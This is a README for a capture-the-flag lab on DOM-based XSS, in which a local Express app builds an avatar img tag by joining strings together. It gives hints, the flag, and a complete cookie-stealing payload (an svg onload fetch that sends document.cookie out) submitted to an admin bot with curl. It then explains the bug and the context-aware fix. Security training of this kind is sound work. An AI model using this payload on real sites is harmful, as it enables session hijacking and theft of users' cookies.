# DOM-based XSS — Hard

**Category:** 03-xss
**Stack:** Node.js / Express (server) + vanilla JS (the bug, client-side) / jsdom (admin bot)
**Difficulty:** Hard — no blacklist at all; the bug is purely about HTML context

## Real-World Context

This is one of the most common real DOM XSS patterns in actual bug
bounty reports: a developer builds an `<img>` (or similar) tag as a
string for an avatar/profile-picture feature, concatenating in a
user-controlled value with no idea that an HTML *attribute* needs
different escaping than HTML *text content* does. No filter was
"defeated" here — there never was one. The bug is a pure context
mismatch.

## Objective

WelcomeHub now builds an avatar `<img>` tag from a fragment-supplied
filename "seed", concatenated directly into the `src` attribute. Break
out of that attribute.

Flag: `FLAG{dom_xss_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11203
```

Visit: `http://localhost:11203`

## Tools to Use

- **View source / DevTools** — read the inline script; the whole bug is
  one line of string concatenation
- **curl** — to submit the crafted URL for review

## Hints

1. View source on `/welcome` — your fragment value now lands inside an
   `src="..."` attribute, not as visible text.
2. You don't need any blacklisted word here. You need a `"` to close
   the attribute, then a `>` to close the tag itself.
3. Once you've closed the `<img>` tag, you're just writing fresh HTML
   into the page — inject a brand new element with its own self-firing
   event, exactly like the easy tier.
4. The leftover text after your injected tag (the rest of the original
   template) doesn't need to be clean HTML — it just needs to not break
   the parse in a way that stops your payload from running.

## Curl Hints

```bash
PAYLOAD=$(python3 -c "
import urllib.parse
p = 'x.png\"><svg onload=fetch(\'/exfil?stolen=\'+document.cookie)>'
print(urllib.parse.quote(p))
")

curl -s -X POST http://localhost:11203/report-to-admin \
  --data-urlencode "url=http://localhost:11203/welcome#$PAYLOAD"

sleep 2
curl -s http://localhost:11203/check-solve
```

## What's Actually Happening (read after solving)

```js
document.getElementById('greeting').innerHTML =
  '<img src="/avatars/' + avatarSeed + '.png" class="avatar"> Welcome!';   // 🚨
```

With `avatarSeed = x.png"><svg onload=fetch('/exfil?stolen='+document.cookie)>`,
the resulting markup becomes:

```html
<img src="/avatars/x.png"><svg onload=fetch('/exfil?stolen='+document.cookie)>.png" class="avatar"> Welcome!
```

The `"` closes the `src` attribute early, the following `>` closes the
`<img>` tag itself, and everything after that is parsed as brand-new
sibling HTML — including a fresh `<svg onload=...>` element that fires
immediately. The leftover `.png" class="avatar">` text is just inert
text content at that point; the HTML parser doesn't care that it looks
like broken attribute syntax once it's outside any tag.

The fix: escape for the *specific* context a value is written into.
Text content needs HTML-entity encoding; an attribute value needs that
plus quote-awareness; a URL used as an attribute value also needs
scheme validation (so `javascript:` can't sneak in as an `href`/`src`).
A string-concatenation template can never get this right by accident —
use the DOM API directly (`img.src = avatarSeed` as a property
assignment, or `setAttribute`) instead of building HTML as a string at
all, since both of those treat the value as plain data, never as markup.
